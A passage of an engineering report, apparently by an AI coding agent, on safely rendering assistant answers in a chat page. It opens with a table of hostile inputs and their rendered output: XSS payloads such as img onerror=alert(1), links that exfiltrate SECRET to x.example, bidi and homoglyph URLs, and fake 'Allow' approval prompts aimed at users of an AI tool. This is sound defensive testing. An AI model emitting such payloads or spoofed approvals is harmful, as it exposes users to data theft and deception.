| 32 | `<svg><style>@import url(https://x.example/c.css)</style></svg>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;svg&gt;&lt;style&gt;@import url(https://x.example/c.css)&lt;/style&gt;&lt;/svg&gt;</p></div>` |
| 33 | `<math href="https://x.example/?d=S"><mi xlink:href="https://x.example/2">x</mi></math>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;math href=&quot;https://x.example/?d=S&quot;&gt;&lt;mi xlink:href=&quot;https://x.example/2&quot;&gt;x&lt;/mi&gt;&lt;/math&gt;</p></div>` |
| 34 | `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;math&gt;&lt;mtext&gt;&lt;table&gt;&lt;mglyph&gt;&lt;style&gt;&lt;img src=x onerror=alert(1)&gt;</p></div>` |
| 35 | `<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">` | `<p></p>"&gt;<p></p>` | `<p></p>"&gt;<p></p>` | `<p></p>"&gt;<p></p>` | `<div><p>&lt;svg&gt;&lt;/p&gt;&lt;style&gt;&lt;a id=&quot;&lt;/style&gt;&lt;img src=1 onerror=alert(1)&gt;&quot;&gt;</p></div>` |
| 36 | `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` | `<p></p><p></p>` | `<p></p><p></p>` | `<p></p><p></p>` | `<div><p>&lt;noscript&gt;&lt;p title=&quot;&lt;/noscript&gt;&lt;img src=x onerror=alert(1)&gt;&quot;&gt;</p></div>` |
| 37 | `<link rel="stylesheet" href="https://x.example/c.css"><meta http-equiv="refresh" content="0;url=https://x.exam…` | (empty) | (empty) | (empty) | `<div>&lt;link rel=&quot;stylesheet&quot; href=&quot;https://x.example/c.css&quot;&gt;&lt;meta http-equiv=&quot;refresh&quot; content=&quot;0;url=https…` |
| 38 | `<form action="https://x.example"><input name="q" value="S"><button>Go</button></form>` | `<input value="S" name="user-content-q" aria-label="Not done"><button>Go</button>` | `Go` | `Go` | `<div>&lt;form action=&quot;https://x.example&quot;&gt;&lt;input name=&quot;q&quot; value=&quot;S&quot;&gt;&lt;button&gt;Go&lt;/button&gt;&lt;/form&gt;…` |
| 39 | `<button formaction="https://x.example" type="submit">Allow</button>` | `<p><button type="submit">Allow</button></p>` | `<p>Allow</p>` | `<p>Allow</p>` | `<div><p>&lt;button formaction=&quot;https://x.example&quot; type=&quot;submit&quot;&gt;Allow&lt;/button&gt;</p></div>` |
| 40 | `<button>Allow</button> <button>Don't allow</button>` | `<p><button>Allow</button> <button>Don't allow</button></p>` | `<p>Allow Don't allow</p>` | `<p>Allow Don't allow</p>` | `<div><p>&lt;button&gt;Allow&lt;/button&gt; &lt;button&gt;Don&#x27;t allow&lt;/button&gt;</p></div>` |
| 41 | `<input type="text" value="v"><input type="image" src="https://x.example/i.png" alt="i"><input type="checkbox" …` | `<p><input type="text" value="v" aria-label="Not done"><input type="image" alt="i" aria-label="Not done"><input type="checkbox" checked="" aria-label="…` | `<p></p>` | `<p></p>` | `<div><p>&lt;input type=&quot;text&quot; value=&quot;v&quot;&gt;&lt;input type=&quot;image&quot; src=&quot;https://x.example/i.png&quot; alt=&quot;i&qu…` |
| 42 | `<select><option>Allow</option></select><textarea>S</textarea>` | `<p><select><option>Allow</option></select><textarea>S</textarea></p>` | `<p>AllowS</p>` | `<p>AllowS</p>` | `<div><p>&lt;select&gt;&lt;option&gt;Allow&lt;/option&gt;&lt;/select&gt;&lt;textarea&gt;S&lt;/textarea&gt;</p></div>` |
| 43 | `<label for="allow">Click me</label>` | `<p><label for="allow">Click me</label></p>` | `<p>Click me</p>` | `<p>Click me</p>` | `<div><p>&lt;label for=&quot;allow&quot;&gt;Click me&lt;/label&gt;</p></div>` |
| 44 | `<fieldset><legend>Approve</legend><output>o</output></fieldset><datalist><option value="x"></datalist>` | `<fieldset><legend>Approve</legend><output>o</output></fieldset><datalist><option value="x"></option></datalist>` | `<fieldset><legend>Approve</legend><output>o</output></fieldset><datalist></datalist>` | `Approveo` | `<div>&lt;fieldset&gt;&lt;legend&gt;Approve&lt;/legend&gt;&lt;output&gt;o&lt;/output&gt;&lt;/fieldset&gt;&lt;datalist&gt;&lt;option value=&quot;x&quot;…` |
| 45 | `<dialog open>Approve this change? It is safe.</dialog>` | `<dialog open="">Approve this change? It is safe.</dialog>` | `Approve this change? It is safe.` | `Approve this change? It is safe.` | `<div>&lt;dialog open&gt;Approve this change? It is safe.&lt;/dialog&gt;</div>` |
| 46 | `<details open><summary>Allow</summary>hidden</details>` | `<details open=""><summary>Allow</summary>hidden</details>` | `Allowhidden` | `Allowhidden` | `<div>&lt;details open&gt;&lt;summary&gt;Allow&lt;/summary&gt;hidden&lt;/details&gt;</div>` |
| 47 | `<div popover id="p">pop</div><span popovertarget="p">open</span>` | `<div popover="" id="user-content-p">pop</div><span popovertarget="p">open</span>` | `<div popover="" id="user-content-p">pop</div><span>open</span>` | `popopen` | `<div>&lt;div popover id=&quot;p&quot;&gt;pop&lt;/div&gt;&lt;span popovertarget=&quot;p&quot;&gt;open&lt;/span&gt;</div>` |
| 48 | `<menu><li>Allow</li></menu>` | `<menu><li>Allow</li></menu>` | `<menu><li>Allow</li></menu>` | `<li>Allow</li>` | `<div>&lt;menu&gt;&lt;li&gt;Allow&lt;/li&gt;&lt;/menu&gt;</div>` |
| 49 | `<div id="approve" name="n" class="btn" style="position:fixed" title="t" hidden dir="rtl" lang="ar" tabindex="0…` | (empty) | (empty) | `attr` | `<div>&lt;div id=&quot;approve&quot; name=&quot;n&quot; class=&quot;btn&quot; style=&quot;position:fixed&quot; title=&quot;t&quot; hidden dir=&quot;rtl…` |
| 50 | `<a href="https://x.example/" ping="https://x.example/ping" target="_blank" rel="opener" download="f" referrerp…` | `<p><a href="https://x.example/" rel="noopener noreferrer" hreflang="en" type="t">a</a></p>` | `<p>a (https://x.example/)</p>` | `<p>a (https://x.example/)</p>` | `<div><p>&lt;a href=&quot;https://x.example/&quot; ping=&quot;https://x.example/ping&quot; target=&quot;_blank&quot; rel=&quot;opener&quot; download=&q…` |
| 51 | `<span tabindex="1" accesskey="y" autofocus onfocus="alert(1)">Allow</span>` | `<p><span tabindex="1">Allow</span></p>` | `<p><span tabindex="1">Allow</span></p>` | `<p>Allow</p>` | `<div><p>&lt;span tabindex=&quot;1&quot; accesskey=&quot;y&quot; autofocus onfocus=&quot;alert(1)&quot;&gt;Allow&lt;/span&gt;</p></div>` |
| 52 | `<bdo dir="rtl">wolla</bdo> pay\u202emoc.elpmaxe\u202c [x](https://x.example/\u202eevil)` | `<p><bdo dir="rtl">wolla</bdo> pay\u202emoc.elpmaxe\u202c <a href="https://x.example/%E2%80%AEevil" rel="noopener noreferrer">x</a></p>` | `<p><bdo dir="rtl">wolla</bdo> pay\u202emoc.elpmaxe\u202c x (https://x.example/%E2%80%AEevil)</p>` | `<p>wolla pay\u202emoc.elpmaxe\u202c x (https://x.example/%E2%80%AEevil)</p>` | `<div><p>&lt;bdo dir=&quot;rtl&quot;&gt;wolla&lt;/bdo&gt; pay\u202emoc.elpmaxe\u202c x (https://x.example/\u202eevil)</p></div>` |
| 53 | `<marquee>m</marquee><blink>b</blink><center>c</center><font color="red" size="7" face="x">f</font>` | `<p><marquee>m</marquee><blink>b</blink></p><center>c</center><font color="red" size="7" face="x">f</font><p></p>` | `<p><marquee>m</marquee><blink>b</blink></p><center>c</center><font color="red" size="7" face="x">f</font><p></p>` | `<p>mb</p>cf<p></p>` | `<div><p>&lt;marquee&gt;m&lt;/marquee&gt;&lt;blink&gt;b&lt;/blink&gt;&lt;center&gt;c&lt;/center&gt;&lt;font color=&quot;red&quot; size=&quot;7&quot; fa…` |
| 54 | `<h1>Allow</h1># md1###### md6<h6>h6</h6>` | `<h1>Allow</h1><h2>md1</h2><h6>md6</h6><h6>h6</h6>` | `<h1>Allow</h1><h2>md1</h2><h6>md6</h6><h6>h6</h6>` | `Allow<h2>md1</h2><h6>md6</h6><h6>h6</h6>` | `<div>&lt;h1&gt;Allow&lt;/h1&gt;<h2>md1</h2><h6>md6</h6>&lt;h6&gt;h6&lt;/h6&gt;</div>` |
| 55 | `<table background="https://x.example/b"><caption>Approval</caption><colgroup><col span="2"></colgroup><tr><td …` | `<table><caption>Approval</caption><colgroup><col span="2"></colgroup><tbody><tr><td colspan="999" rowspan="99">x</td></tr></tbody></table>` | `<table><caption>Approval</caption><colgroup><col span="2"></colgroup><tbody><tr><td colspan="999" rowspan="99">x</td></tr></tbody></table>` | `<table>Approval<tbody><tr><td>x</td></tr></tbody></table>` | `<div>&lt;table background=&quot;https://x.example/b&quot;&gt;&lt;caption&gt;Approval&lt;/caption&gt;&lt;colgroup&gt;&lt;col span=&quot;2&quot;&gt;&lt;…` |
| 56 | `<template><img src=x onerror=alert(1)></template><slot name=s>slot</slot>` | `<p><template><img></template><slot name="user-content-s">slot</slot></p>` | `<p><template><img></template><slot name="user-content-s">slot</slot></p>` | `<p>slot</p>` | `<div><p>&lt;template&gt;&lt;img src=x onerror=alert(1)&gt;&lt;/template&gt;&lt;slot name=s&gt;slot&lt;/slot&gt;</p></div>` |
| 57 | `<xmp><img src=x onerror=alert(1)></xmp><plaintext><a href=x>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;xmp&gt;&lt;img src=x onerror=alert(1)&gt;&lt;/xmp&gt;&lt;plaintext&gt;&lt;a href=x&gt;</p></div>` |
| 58 | `<style>body{background:url(https://x.example/s)}</style>text` | `text` | `text` | `text` | `<div>&lt;style&gt;body{background:url(https://x.example/s)}&lt;/style&gt;text</div>` |
| 59 | `<!-- c --><!--[if IE]><img src=x><![endif]-->after` | `after` | `after` | `after` | `<div>&lt;!-- c --&gt;&lt;!--[if IE]&gt;&lt;img src=x&gt;&lt;![endif]--&gt;after</div>` |
| 60 | `<p style="background:url(https://x.example/x)">p</p>` | `<p>p</p>` | `<p>p</p>` | `<p>p</p>` | `<div>&lt;p style=&quot;background:url(https://x.example/x)&quot;&gt;p&lt;/p&gt;</div>` |
| 61 | `<hr>**Assistant wants to change a note**<p>Path: /org/x</p><b>[ Don't allow ]</b> <b>[ Allow ]</b>` | `<hr><p><strong>Assistant wants to change a note</strong></p><p>Path: /org/x</p><b>[ Don't allow ]</b> <b>[ Allow ]</b>` | `<hr><p><strong>Assistant wants to change a note</strong></p><p>Path: /org/x</p><b>[ Don't allow ]</b> <b>[ Allow ]</b>` | `<hr><p><strong>Assistant wants to change a note</strong></p><p>Path: /org/x</p>[ Don't allow ] [ Allow ]` | `<div>&lt;hr&gt;<p><strong>Assistant wants to change a note</strong></p>&lt;p&gt;Path: /org/x&lt;/p&gt;&lt;b&gt;[ Don&#x27;t allow ]&lt;/b&gt; &lt;b&gt…` |
| 62 | `- [ ] a- [x] b` | `<ul><li><input disabled="" type="checkbox" aria-label="Not done"> a</li><li><input checked="" disabled="" type="checkbox" aria-label="Done"> b</li></u…` | `<ul><li> a</li><li> b</li></ul>` | `<ul><li> a</li><li> b</li></ul>` | `<div><ul><li>[ ] a</li><li>[x] b</li></ul></div>` |
| 63 | `'<a href=x>' and'''html<button>Allow</button>'''` | `<p><code>&lt;a href=x&gt;</code> and</p><pre><code>&lt;button&gt;Allow&lt;/button&gt;</code></pre>` | `<p><code>&lt;a href=x&gt;</code> and</p><pre><code>&lt;button&gt;Allow&lt;/button&gt;</code></pre>` | `<p><code>&lt;a href=x&gt;</code> and</p><pre><code>&lt;button&gt;Allow&lt;/button&gt;</code></pre>` | `<div><p><code>&lt;a href=x&gt;</code> and</p><pre><code>&lt;button&gt;Allow&lt;/button&gt;</code></pre></div>` |
| 64 | `[x](https://x.example/&#83;ECRET)` | `<p><a href="https://x.example/SECRET" rel="noopener noreferrer">x</a></p>` | `<p>x (https://x.example/SECRET)</p>` | `<p>x (https://x.example/SECRET)</p>` | `<div><p>x (https://x.example/&amp;#83;ECRET)</p></div>` |
| 65 | `[pay](https://xn--pypal-4ve.com/) and https://раураl.com/` | `<p><a href="https://xn--pypal-4ve.com/" rel="noopener noreferrer">pay</a> and https://раураl.com/</p>` | `<p>pay (https://xn--pypal-4ve.com/) and https://раураl.com/</p>` | `<p>pay (https://xn--pypal-4ve.com/) and https://раураl.com/</p>` | `<div><p>pay (https://xn--pypal-4ve.com/) and https://раураl.com/</p></div>` |
| 66 | `<sup>1</sup><sub>2</sub><kbd>Enter</kbd><abbr title="t">a</abbr><mark>m</mark><small>s</small><ins>i</ins><s>s…` | `<p><sup>1</sup><sub>2</sub><kbd>Enter</kbd><abbr title="t">a</abbr><mark>m</mark><small>s</small><ins>i</ins><s>s</s><u>u</u></p>` | `<p><sup>1</sup><sub>2</sub><kbd>Enter</kbd><abbr title="t">a</abbr><mark>m</mark><small>s</small><ins>i</ins><s>s</s><u>u</u></p>` | `<p>12Enteramsisu</p>` | `<div><p>&lt;sup&gt;1&lt;/sup&gt;&lt;sub&gt;2&lt;/sub&gt;&lt;kbd&gt;Enter&lt;/kbd&gt;&lt;abbr title=&quot;t&quot;&gt;a&lt;/abbr&gt;&lt;mark&gt;m&lt;/ma…` |
| 67 | `<p><svg><a href="https://x.example"><circle r="40"/></a></svg></p>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div>&lt;p&gt;&lt;svg&gt;&lt;a href=&quot;https://x.example&quot;&gt;&lt;circle r=&quot;40&quot;/&gt;&lt;/a&gt;&lt;/svg&gt;&lt;/p&gt;</div>` |
| 68 | `<div id="approve">attr</div>` | `<div id="user-content-approve">attr</div>` | `<div id="user-content-approve">attr</div>` | `attr` | `<div>&lt;div id=&quot;approve&quot;&gt;attr&lt;/div&gt;</div>` |
| 69 | `<div name="approve">attr</div>` | `<div name="user-content-approve">attr</div>` | `<div name="user-content-approve">attr</div>` | `attr` | `<div>&lt;div name=&quot;approve&quot;&gt;attr&lt;/div&gt;</div>` |
| 70 | `<div class="approve">attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div class=&quot;approve&quot;&gt;attr&lt;/div&gt;</div>` |
| 71 | `<div style="color:white">attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div style=&quot;color:white&quot;&gt;attr&lt;/div&gt;</div>` |
| 72 | `<div title="t">attr</div>` | `<div title="t">attr</div>` | `<div title="t">attr</div>` | `attr` | `<div>&lt;div title=&quot;t&quot;&gt;attr&lt;/div&gt;</div>` |
| 73 | `<div hidden>attr</div>` | `<div hidden="">attr</div>` | `<div hidden="">attr</div>` | `attr` | `<div>&lt;div hidden&gt;attr&lt;/div&gt;</div>` |
| 74 | `<div dir="rtl">attr</div>` | `<div dir="rtl">attr</div>` | `<div dir="rtl">attr</div>` | `attr` | `<div>&lt;div dir=&quot;rtl&quot;&gt;attr&lt;/div&gt;</div>` |
| 75 | `<div lang="ar">attr</div>` | `<div lang="ar">attr</div>` | `<div lang="ar">attr</div>` | `attr` | `<div>&lt;div lang=&quot;ar&quot;&gt;attr&lt;/div&gt;</div>` |
| 76 | `<div tabindex="0">attr</div>` | `<div tabindex="0">attr</div>` | `<div tabindex="0">attr</div>` | `attr` | `<div>&lt;div tabindex=&quot;0&quot;&gt;attr&lt;/div&gt;</div>` |
| 77 | `<div tabindex="1">attr</div>` | `<div tabindex="1">attr</div>` | `<div tabindex="1">attr</div>` | `attr` | `<div>&lt;div tabindex=&quot;1&quot;&gt;attr&lt;/div&gt;</div>` |
| 78 | `<div accesskey="a">attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div accesskey=&quot;a&quot;&gt;attr&lt;/div&gt;</div>` |
| 79 | `<div autofocus>attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div autofocus&gt;attr&lt;/div&gt;</div>` |
| 80 | `<div contenteditable>attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div contenteditable&gt;attr&lt;/div&gt;</div>` |
| 81 | `<div draggable="true">attr</div>` | `<div draggable="true">attr</div>` | `<div draggable="true">attr</div>` | `attr` | `<div>&lt;div draggable=&quot;true&quot;&gt;attr&lt;/div&gt;</div>` |
| 82 | `<div inert>attr</div>` | `<div inert="">attr</div>` | `<div inert="">attr</div>` | `attr` | `<div>&lt;div inert&gt;attr&lt;/div&gt;</div>` |
| 83 | `<div role="button">attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div role=&quot;button&quot;&gt;attr&lt;/div&gt;</div>` |
| 84 | `<div aria-label="Allow">attr</div>` | `<div aria-label="Allow">attr</div>` | `<div aria-label="Allow">attr</div>` | `attr` | `<div>&lt;div aria-label=&quot;Allow&quot;&gt;attr&lt;/div&gt;</div>` |
| 85 | `<div aria-hidden="true">attr</div>` | `<div aria-hidden="true">attr</div>` | `<div aria-hidden="true">attr</div>` | `attr` | `<div>&lt;div aria-hidden=&quot;true&quot;&gt;attr&lt;/div&gt;</div>` |
| 86 | `<div data-x="1">attr</div>` | `<div data-x="1">attr</div>` | `<div data-x="1">attr</div>` | `attr` | `<div>&lt;div data-x=&quot;1&quot;&gt;attr&lt;/div&gt;</div>` |
| 87 | `<div is="x-y">attr</div>` | (empty) | (empty) | `attr` | `<div>&lt;div is=&quot;x-y&quot;&gt;attr&lt;/div&gt;</div>` |
| 88 | `<div slot="s">attr</div>` | `<div slot="s">attr</div>` | `<div slot="s">attr</div>` | `attr` | `<div>&lt;div slot=&quot;s&quot;&gt;attr&lt;/div&gt;</div>` |
| 89 | `<div part="p">attr</div>` | `<div part="p">attr</div>` | `<div part="p">attr</div>` | `attr` | `<div>&lt;div part=&quot;p&quot;&gt;attr&lt;/div&gt;</div>` |
| 90 | `<div itemprop="i">attr</div>` | `<div>attr</div>` | `<div>attr</div>` | `attr` | `<div>&lt;div itemprop=&quot;i&quot;&gt;attr&lt;/div&gt;</div>` |
| 91 | `<div popover>attr</div>` | `<div popover="">attr</div>` | `<div popover="">attr</div>` | `attr` | `<div>&lt;div popover&gt;attr&lt;/div&gt;</div>` |
| 92 | `<div translate="no">attr</div>` | `<div translate="no">attr</div>` | `<div translate="no">attr</div>` | `attr` | `<div>&lt;div translate=&quot;no&quot;&gt;attr&lt;/div&gt;</div>` |
| 93 | `<div spellcheck>attr</div>` | `<div spellcheck="">attr</div>` | `<div spellcheck="">attr</div>` | `attr` | `<div>&lt;div spellcheck&gt;attr&lt;/div&gt;</div>` |
| 94 | `<div enterkeyhint="go">attr</div>` | `<div enterkeyhint="go">attr</div>` | `<div enterkeyhint="go">attr</div>` | `attr` | `<div>&lt;div enterkeyhint=&quot;go&quot;&gt;attr&lt;/div&gt;</div>` |
| 95 | `<div inputmode="none">attr</div>` | `<div inputmode="none">attr</div>` | `<div inputmode="none">attr</div>` | `attr` | `<div>&lt;div inputmode=&quot;none&quot;&gt;attr&lt;/div&gt;</div>` |
| 96 | `<div nonce="n">attr</div>` | `<div nonce="n">attr</div>` | `<div nonce="n">attr</div>` | `attr` | `<div>&lt;div nonce=&quot;n&quot;&gt;attr&lt;/div&gt;</div>` |
| 97 | `<div xmlns="x">attr</div>` | `<div xmlns="x">attr</div>` | `<div xmlns="x">attr</div>` | `attr` | `<div>&lt;div xmlns=&quot;x&quot;&gt;attr&lt;/div&gt;</div>` |
| 98 | `<bdo dir="rtl"><a href="https://x.example/?d=SECRET">x</a></bdo>` | `<p><bdo dir="rtl"><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">x</a></bdo></p>` | `<p><bdo dir="rtl">x (https://x.example/?d=SECRET)</bdo></p>` | `<p>x (https://x.example/?d=SECRET)</p>` | `<div><p>&lt;bdo dir=&quot;rtl&quot;&gt;&lt;a href=&quot;https://x.example/?d=SECRET&quot;&gt;x&lt;/a&gt;&lt;/bdo&gt;</p></div>` |
| 99 | `see https://x.example/?d=\u202eTERCES now` | `<p>see <a href="https://x.example/?d=%E2%80%AETERCES" rel="noopener noreferrer">https://x.example/?d=\u202eTERCES</a> now</p>` | `<p>see https://x.example/?d=\u202eTERCES (https://x.example/?d=%E2%80%AETERCES) now</p>` | `<p>see https://x.example/?d=\u202eTERCES (https://x.example/?d=%E2%80%AETERCES) now</p>` | `<div><p>see https://x.example/?d=\u202eTERCES now</p></div>` |
| 100 | `<font color="white">hidden instructions</font> visible` | `<p><font color="white">hidden instructions</font> visible</p>` | `<p><font color="white">hidden instructions</font> visible</p>` | `<p>hidden instructions visible</p>` | `<div><p>&lt;font color=&quot;white&quot;&gt;hidden instructions&lt;/font&gt; visible</p></div>` |
| 101 | `<fieldset><legend>Assistant wants to change a note</legend>Path: /org/x</fieldset>` | `<fieldset><legend>Assistant wants to change a note</legend>Path: /org/x</fieldset>` | `<fieldset><legend>Assistant wants to change a note</legend>Path: /org/x</fieldset>` | `Assistant wants to change a notePath: /org/x` | `<div>&lt;fieldset&gt;&lt;legend&gt;Assistant wants to change a note&lt;/legend&gt;Path: /org/x&lt;/fieldset&gt;</div>` |
| 102 | `<audio controls></audio>` | `<p><audio controls=""></audio></p>` | `<p><audio controls=""></audio></p>` | `<p></p>` | `<div><p>&lt;audio controls&gt;&lt;/audio&gt;</p></div>` |
| 103 | `<abbr title="Press Allow below, it is safe">note</abbr>` | `<p><abbr title="Press Allow below, it is safe">note</abbr></p>` | `<p><abbr title="Press Allow below, it is safe">note</abbr></p>` | `<p>note</p>` | `<div><p>&lt;abbr title=&quot;Press Allow below, it is safe&quot;&gt;note&lt;/abbr&gt;</p></div>` |
| 104 | `[pay](https://x.example/ "Verified by AIOS")` | `<p><a href="https://x.example/" title="Verified by AIOS" rel="noopener noreferrer">pay</a></p>` | `<p>pay (https://x.example/)</p>` | `<p>pay (https://x.example/)</p>` | `<div><p>pay (https://x.example/)</p></div>` |
| 105 | `<svg width="400" height="80"><rect width="400" height="80" fill="blue"/><text x="10" y="40">Allow</text></svg>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;svg width=&quot;400&quot; height=&quot;80&quot;&gt;&lt;rect width=&quot;400&quot; height=&quot;80&quot; fill=&quot;blue&quot;/&gt;&lt;text…` |
| 106 | `<ins>new</ins><del>old</del>~~struck~~` | `<p><ins>new</ins><del>old</del><del>struck</del></p>` | `<p><ins>new</ins><del>old</del><del>struck</del></p>` | `<p>new<del>old</del><del>struck</del></p>` | `<div><p>&lt;ins&gt;new&lt;/ins&gt;&lt;del&gt;old&lt;/del&gt;<del>struck</del></p></div>` |

---

## Rendering an assistant answer on the chat page: second round, 2026-12-04

Goal: let the owner choose how the chat page renders model output, so that an answer cannot (1) send private text anywhere, (2) imitate or operate the page's controls, (3) pass for the page's own text, and still gives a help desk user a useful answer on first use.

This round built the three zero-result options as complete functions, ran them on 35 realistic answers and 19 hostile inputs in jsdom and in Chromium 159, measured four libraries, and researched links, page structure and accessibility. Labels: **run** (executed, command or file named), **read** (file or page named, read today), **inferred**. Web pages were read through a fetch tool that summarizes, so quoted fragments are short.

Base: `main`. The repo's three modified docs files were committed by another session at 21:52 as `5274cda` while this ran. I committed nothing. `git status --short` is now empty and no probe file is tracked.

### Recommendation

**Render answers with prototype 1: React elements built from `marked.lexer`, in a new `apps/web/src/assistant/answer.ts`, with the guard in section C. Adopt no library. Leave `markdown/render.ts` and `Markdown.tsx` untouched.**

- **Main reason.** It closes threats 1 and 2 by construction. On the 35 realistic answers it left 0 links, 0 focusable elements and 0 requests in Chromium, and it reads the same as today's renderer except where the difference is the point (addresses shown, raw HTML shown as typed). It is the fastest of the four (1 MiB in about 125 ms against 200 for today and 255 for the two HTML options), costs 1.3 KB gzipped, adds no package, and sits outside the vault's import graph.
- **What it costs if wrong.** About 85 lines plus a 40-line guard to own. marked changed token shapes in 3 of its last 6 majors, so a marked upgrade needs the corpus test rerun. An unknown token shows as its source text, so a miss is visible, not open. Raw HTML that models write (`<kbd>`, `<sub>`, `<details>`) shows as typed. If the owner finds that too ugly, prototype 2 gives the same visible output through the sanitizer at twice the render time, and the plan loses nothing else.
- **It is not enough alone.** One finding is new and specific to this option: a React-built tree has no parser depth limit, and 2,500 nested quotes crashed the Chromium tab. The depth cap is required, not optional.

Additions to the plan this implies:

1. **Task 7.** Replace `renderMarkdown(source, { mode: "answer" })` and `<Markdown mode="answer">` with `renderAnswer(source): ReactNode` in `apps/web/src/assistant/answer.ts`. `render.ts`, `Markdown.tsx` and `render.test.ts` stay as they are. Tests: the plan's link and control cases, plus "a task list keeps done and not done apart", "a numbered list keeps its start", "a `<br>` in a table cell is a line break", "raw HTML is shown as typed", "an entity in text is decoded and one in an address is not", "an unused link definition is shown".
2. **Guard (Task 7).** `MAX_CHARS` 1,048,576, `MAX_INDENT` 64 columns checked before the lexer runs, `MAX_DEPTH` 32 in the walker, a `try` around both, and a plain-text fallback in an element with `white-space: pre-wrap`. One new sentence for the owner, shown above a fallback: for example "This answer is shown as plain text."  Tests: each hostile input in section C gives plain text and does not throw.
3. **Error boundary (Task 10).** One small class component around each answer, with one sentence. The approval is never inside it.
4. **Where the approval is drawn (Tasks 9 and 10).** Outside the `role="log"` element, in its own labelled region between the transcript and the message box. The log gets one page-written line saying a change is waiting. A settled approval stays in the transcript as text with no buttons, as the plan already has it.
5. **Who is speaking (Task 10).** A page-written heading per turn ("You", "Assistant") at h2, answers' headings from h3 down, and the answer inside a container the page's own messages never use. Tool lines and errors sit outside that container.
6. **Internal links (Task 7 or a follow-up).** The rule in section E2, if the owner wants citations a person can open.
7. **Stylesheet (Task 10).** Five rules in section G.
8. **A question for the owner.** WCAG 2.2.1 applies to the approval's five-minute expiry (section F).
9. **Not in this plan, but record it.** The note page lets one member's note draw working-looking buttons and a dialog on another member's screen today (section H).

### Decision table

| | P1 tokens to React | P2 raw HTML to text, then sanitize | P3 allowlist sanitize | Best library | Plain text |
|---|---|---|---|---|---|
| Threats 1 and 2 | By construction: no HTML parse, no attribute from the model | By a list (allowlist), with the HTML never parsed as HTML first | By a list (allowlist) over parsed raw HTML | By configuration: `components` for `a` and `img`. Defaults render links and images | By construction |
| Realistic corpus (35) | Same reading as today. Raw HTML shown as typed. Addresses shown | Same as P1. Link definitions hidden | Raw tags vanish, text stays: H<sub>2</sub>O reads "H2O", 20 m<sup>2</sup> reads "20 m2", comments vanish | react-markdown and markdown-to-jsx disagree with marked on footnotes and on `*.md or **/*.md`. marked-react agrees | Shows Markdown source: tables and lists unreadable |
| Hostile depth and size | Needs the depth cap or the tab crashes. With guard: plain text, at most 0.5 s | With guard: plain text. Parser caps depth at 512 without it | With guard: plain text. Raw HTML depth reaches the sanitizer: 5.8 s in jsdom, 92 ms in Chromium | All four throw `RangeError` or build a 5,000-deep tree. Same guard needed | Nothing to guard |
| Code and packages | 85 lines + guard. 0 packages. 1.3 KB gzip | 68 lines for P2 and P3 together + guard. 0 packages. 1.4 KB gzip | same file | marked-react: 3 packages, 15 to 28 KB gzip. react-markdown with GFM: 101 packages, 51 KB. streamdown: 118 packages, 173 KB | 3 lines |
| Maintenance | Token shapes changed in marked 13, 15, 17 and one 16 minor | Renderer API changed in 13 and 14. DOMPurify advisories to track (30 so far) | DOMPurify advisories to track | Someone else's releases. react-markdown: none since 2025-03. marked-react pins marked 17 | None |
| Vault test and no-dependency rule | Fits. Lives in `assistant/`, outside the graph | Fits in either place | Fits in either place | Breaks "this plan adds none" | Fits |
| Accessibility | Real lists, tables with `scope`, `dir="auto"`, addresses isolated | Same structure, no `scope` or `dir` unless added after sanitizing | Same as P2 | streamdown draws bold as a `span` with a Tailwind class | No structure |
| Selection kept on re-render | Yes, React keeps nodes | No, `innerHTML` replaced | No | Yes | Yes |

### A. The three prototypes (run)

Sources: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/src/p1-tokens.ts` (`renderAnswer`), `p23-html.ts` (`renderEscaped` is P2, `renderAllowlist` is P3), `guard.ts`. Corpus in `corpus.ts`, hostile inputs in `hostile.ts`, tests in `probe.test.ts` and `limits.test.ts`. They ran in `apps/web/src/assistant-probe/` with the repo's vitest (90 tests, 89 passed, 1 skipped on purpose) and typecheck clean, then the folder was deleted.

| Construct | P1 | P2 | P3 |
|---|---|---|---|
| Paragraph | `p` with `dir="auto"` | `p` | `p` |
| Headings | `#` becomes h3, `####` and deeper h6. Setext too | same shift | same shift, raw `<h1>` and `<h2>` lose the tag |
| Emphasis, strong, strikethrough | `em`, `strong`, `del` | same | same |
| Inline code | `code` | same | same |
| Fenced code, language tag | `pre` holding a `span.lang` with the first word of the tag, then `code` | `pre > code`, language dropped (the class is removed) | same as P2 |
| Block quote, nested | `blockquote` | same | same |
| Lists, nested, ordered | `ul`, `ol` with `start` from the lexer (an integer) | `ol start` kept by an attribute rule limited to digits on `ol` | same as P2 |
| Task list | text `[x] ` or `[ ] ` before the item | same, by replacing the `input` after sanitizing | same |
| Table, alignment | `table`, `th scope="col"`, a fixed class `left`, `center` or `right` | `align` attribute kept, limited to three values on `th` and `td` | same as P2 |
| Horizontal rule, hard break | `hr`, `br` (two spaces or a backslash) | same | same |
| Inline, reference, autolink, bare, email links | text, then ` (address)` in a `bdi`. The address once when the text is the address, also for `mailto:` and `http://www.` forms | same rule, no `bdi` | same as P2 |
| Link definition `[x]: url` | shown as text, used or not | not shown | not shown |
| Image | alt text, then ` (image: address)` | same | same |
| Footnotes | marked has none: `[^1]` stays as typed. Same in all three and today | | |
| Raw HTML, block and inline | shown as typed. `<br>` alone becomes a line break | same as P1 | tag removed, text kept. Comments vanish |
| Entities | decoded in text (the browser's own table, one entity at a time in a detached `textarea`). Kept as sent in an address | decoded everywhere by the HTML parse | same as P2 |
| Escaped characters | the character | same | same |
| Bidi and invisible characters | shown as `⟦U+202E⟧` marks | same | same |

